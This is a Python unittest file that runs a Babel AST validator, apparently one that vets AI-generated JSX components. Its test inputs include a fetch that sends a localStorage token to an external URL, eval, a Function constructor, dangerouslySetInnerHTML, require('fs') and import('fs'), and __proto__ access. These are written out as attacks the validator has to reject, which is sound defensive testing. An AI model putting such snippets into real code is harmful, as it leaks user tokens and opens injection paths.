
import json
import os
import subprocess
import unittest

ROOT_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


def validate_via_real_babel_ast(jsx_code_snippet: str) -> dict:
    """Run the actual Babel AST validator using Node.js."""

    node_script = (
        "const { validate } = require('./ai/validator/astValidator');"
        "const result = validate(process.env.AURAGEN_JSX_SNIPPET || '');"
        "console.log(JSON.stringify(result));"
    )

    env = os.environ.copy()
    env["AURAGEN_JSX_SNIPPET"] = jsx_code_snippet

    try:
        proc = subprocess.run(
            ["node", "-e", node_script],
            cwd=ROOT_DIR,
            capture_output=True,
            text=True,
            errors="replace",
            env=env,
            timeout=15
        )

        if proc.returncode == 0 and proc.stdout.strip():
            output_lines = proc.stdout.strip().splitlines()
            return json.loads(output_lines[-1])

        return {
            "passed": False,
            "violations": [
                proc.stderr.strip() or "Validator returned no JSON output"
            ]
        }

    except (FileNotFoundError, subprocess.TimeoutExpired, json.JSONDecodeError) as error:
        return {
            "passed": False,
            "violations": [str(error)]
        }


class TestAISecurityFuzz(unittest.TestCase):

    def test_accepts_safe_approved_component(self):
        safe = (
            'export default function SafeCard({ values, onChange, onSubmit }) {\n'
            '  return <Card className="p-4"><HelpText>Safe</HelpText></Card>;\n'
            '}'
        )

        result = validate_via_real_babel_ast(safe)
        self.assertTrue(
            result.get("passed"),
            f"Expected safe component to pass: {result}"
        )

    def test_rejects_network_and_storage_globals(self):
        attack = (
            'export default function Bad({ values, onChange, onSubmit }) {\n'
            '  fetch("https://example.com?" + window.localStorage.token);\n'
            '  return <Card><HelpText>Bad</HelpText></Card>;\n'
            '}'
        )

        result = validate_via_real_babel_ast(attack)
        self.assertFalse(
            result.get("passed"),
            "Network and browser storage access must be rejected"
        )

    def test_rejects_eval_and_function_constructor(self):
        expressions = [
            'eval("alert(1)")',
            'new Function("return this")()'
        ]

        for expression in expressions:
            with self.subTest(expression=expression):
                attack = (
                    'export default function Bad({ values, onChange, onSubmit }) {\n'
                    f'  {expression};\n'
                    '  return <Card><HelpText>Bad</HelpText></Card>;\n'
                    '}'
                )

                result = validate_via_real_babel_ast(attack)
                self.assertFalse(
                    result.get("passed"),
                    f"{expression} must be rejected"
                )

    def test_rejects_dangerously_set_inner_html(self):
        attack = (
            'export default function Bad({ values, onChange, onSubmit }) {\n'
            '  return <div dangerouslySetInnerHTML={{ __html: "unsafe" }} />;\n'
            '}'
        )

        result = validate_via_real_babel_ast(attack)
        self.assertFalse(
            result.get("passed"),
            "dangerouslySetInnerHTML must be rejected"
        )

    def test_rejects_dynamic_import_and_require(self):
        statements = [
            'require("fs");',
            'import("fs");'
        ]

        for statement in statements:
            with self.subTest(statement=statement):
                attack = (
                    'export default function Bad({ values, onChange, onSubmit }) {\n'
                    f'  {statement}\n'
                    '  return <Card><HelpText>Bad</HelpText></Card>;\n'
                    '}'
                )

                result = validate_via_real_babel_ast(attack)
                self.assertFalse(
                    result.get("passed"),
                    f"{statement} must be rejected"
                )

    def test_rejects_prototype_pollution(self):
        attack = (
            'export default function Bad({ values, onChange, onSubmit }) {\n'
            '  const x = ({}).__proto__;\n'
            '  return <Card><HelpText>{String(x)}</HelpText></Card>;\n'
            '}'
        )

        result = validate_via_real_babel_ast(attack)
        self.assertFalse(
            result.get("passed"),
            "__proto__ access must be rejected"
        )


if __name__ == "__main__":
    print("=" * 70)
    print("AI SECURITY & BABEL AST FUZZ TESTS (REAL VALIDATOR)")
    print("=" * 70)
    unittest.main(verbosity=2)
